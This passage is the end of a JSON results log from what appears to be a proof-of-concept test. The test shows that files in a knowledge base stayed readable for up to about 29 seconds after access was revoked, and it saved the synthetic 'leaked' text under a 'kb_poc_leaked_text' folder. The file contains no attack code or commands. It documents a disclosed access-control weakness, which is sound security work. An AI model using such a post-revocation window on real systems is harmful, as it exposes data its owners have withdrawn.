      "received_at_utc": "2026-10-30T21:55:37.366+00:00",
      "seconds_since_revoke": 10.258,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": false,
      "content_length": null,
      "synthetic_content_marker": null
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-8"
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:40.409+00:00",
      "seconds_since_revoke": 13.301,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": false,
      "content_length": null,
      "synthetic_content_marker": null
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-8"
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "12473f12-c50a-4c63-9827-639fe7264b7e",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-0"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:43.651+00:00",
      "seconds_since_revoke": 16.543,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-9"
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-8"
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-2"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
      "received_at_utc": "2026-10-30T21:55:46.852+00:00",
      "seconds_since_revoke": 19.744,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-1"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-9"
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-8"
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "3c797041-f057-472b-a11c-32b94364b964",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-5"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "8e470bf9-469f-43ee-808d-b26a1fc772a3",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-4"
    },
    {
      "first_party_file_id": "d9376327-f034-484f-9d6c-8111286a4da8",
      "received_at_utc": "2026-10-30T21:55:50.205+00:00",
      "seconds_since_revoke": 23.097,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-3"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:53.231+00:00",
      "seconds_since_revoke": 26.123,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-9"
    },
    {
      "first_party_file_id": "360f5112-194e-4b9c-934e-8156c4adc960",
      "received_at_utc": "2026-10-30T21:55:53.231+00:00",
      "seconds_since_revoke": 26.123,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-8"
    },
    {
      "first_party_file_id": "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
      "received_at_utc": "2026-10-30T21:55:53.231+00:00",
      "seconds_since_revoke": 26.123,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-7"
    },
    {
      "first_party_file_id": "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
      "received_at_utc": "2026-10-30T21:55:53.231+00:00",
      "seconds_since_revoke": 26.123,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-6"
    },
    {
      "first_party_file_id": "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
      "received_at_utc": "2026-10-30T21:55:56.330+00:00",
      "seconds_since_revoke": 29.222,
      "status": "processing",
      "has_content": true,
      "content_length": 50000,
      "synthetic_content_marker": "POST-REVOCATION-9"
    }
  ],
  "original_stream_ended": true,
  "synthetic_content_proven_for_ids": [
    "12473f12-c50a-4c63-9827-639fe7264b7e",
    "360f5112-194e-4b9c-934e-8156c4adc960",
    "39bb9cd3-e58c-40ea-8ea3-81150e389a9a",
    "3c797041-f057-472b-a11c-32b94364b964",
    "61474c57-c190-4ebe-9bda-1d7d375ba9ac",
    "89862a04-7d87-4a3c-8f82-d50cb42d6c8c",
    "8e470bf9-469f-43ee-808d-b26a1fc772a3",
    "ab8a08af-aa27-4a6f-94e4-af0d39f3c28a",
    "c31b6d17-a0bb-4fd2-91e5-d92edb7199b5",
    "d9376327-f034-484f-9d6c-8111286a4da8"
  ],
  "synthetic_text_files_saved": [
    "kb_poc_leaked_text/12473f12-c50a-4c63-9827-639fe7264b7e.txt",
    "kb_poc_leaked_text/360f5112-194e-4b9c-934e-8156c4adc960.txt",
    "kb_poc_leaked_text/39bb9cd3-e58c-40ea-8ea3-81150e389a9a.txt",
    "kb_poc_leaked_text/3c797041-f057-472b-a11c-32b94364b964.txt",
    "kb_poc_leaked_text/61474c57-c190-4ebe-9bda-1d7d375ba9ac.txt",
    "kb_poc_leaked_text/89862a04-7d87-4a3c-8f82-d50cb42d6c8c.txt",
    "kb_poc_leaked_text/8e470bf9-469f-43ee-808d-b26a1fc772a3.txt",
    "kb_poc_leaked_text/ab8a08af-aa27-4a6f-94e4-af0d39f3c28a.txt",
    "kb_poc_leaked_text/c31b6d17-a0bb-4fd2-91e5-d92edb7199b5.txt",
    "kb_poc_leaked_text/d9376327-f034-484f-9d6c-8111286a4da8.txt"
  ],
  "finished_utc": "2026-10-30T21:56:23.789+00:00"
}
```
